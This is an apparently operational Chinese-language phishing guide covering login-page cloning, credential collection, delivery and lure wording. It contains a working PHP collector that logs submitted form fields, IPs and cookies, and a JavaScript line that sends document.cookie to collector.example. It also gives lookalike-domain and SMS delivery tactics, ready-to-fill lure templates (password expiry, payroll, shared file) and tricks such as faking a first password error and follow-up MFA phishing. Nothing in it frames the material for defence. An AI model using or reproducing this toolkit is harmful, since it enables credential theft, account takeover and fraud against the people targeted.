# 钓鱼页克隆、投递与话术（Phishing / Pretexting）

## 1. 克隆登录页

1. 抓目标页：`curl -s http://TARGET/login -o login.html`；或浏览器「另存为完整网页」；
2. 下载 CSS/JS/图片到本地，改写资源相对路径；把 `<form action>` 指向收集端；
3. 采集端（PHP / Node / Python）：

```php
// collect.php — 记录请求体与 Cookie
file_put_contents('creds.log', json_encode([
  'ip' => $_SERVER['REMOTE_ADDR'] ?? '',
  'ua' => $_SERVER['HTTP_USER_AGENT'] ?? '',
  'post' => $_POST,
])."\n", FILE_APPEND);
file_put_contents('cookies.log', json_encode($_COOKIE)."\n", FILE_APPEND);
```

```javascript
// 页面中追加：把非 HttpOnly Cookie / 表单字段外带
fetch('https://collector.example/c?d=' + encodeURIComponent(document.cookie), {mode:'no-cors'});
```

4. 跳转：提交后 302 到真实站点，减少察觉；
5. 伪造提示：`请重新验证身份 / 会话已过期` 等文案。

## 2. 投递方式

- 邮件：相似域名（`login-target.com`）、HTML 正文按钮直链、附件（PDF/HTML）；
- 短信/IM：短链 + 紧迫话术；
- 二维码（邮件/群聊）；
- 水坑/SEO/广告：仿冒官方页面。
- 基础设施：Leads 列表、SMTP 中继/邮件 API、短链服务、隐私域名注册、SPF/DKIM 配置（提高送达率）。

## 3. 话术模板（可替换变量：{公司}、{姓名}、{链接}）

- 密码过期：`您好 {姓名}，您的 {公司} 账号密码将于今日 24:00 过期，请点击链接重新验证：{链接}`；
- 薪资/考勤：`{公司} 本月工资单已生成，请登录核对：{链接}`；
- 共享文档：`{姓名} 向你共享了一份文件「{文档名}」，查看：{链接}`；
- IT 通知：`邮箱容量已满，如未在 24 小时内升级将被停用：{链接}`；
- 短信：`【{公司}】您的验证码异常，请点击 {短链} 验证身份回复 Y 取消。`

## 4. 提高成功率的点

- 发件域名/显示名与真实一致；正文加公司 logo、免责声明；
- 链接短、HTTPS、仿站 1:1；
- 钓鱼页带真实错误提示（第一次故意报密码错误，第二次才录）；
- 移动端适配（70% 用户手机点击）；
- 跟踪点击/提交/停留时间，及时跟进二次钓鱼（MFA 验证码页面）。

## 5. 判据

收到凭据/会话 Cookie，能在真实站点登录成功；记录时间、IP、提交字段。
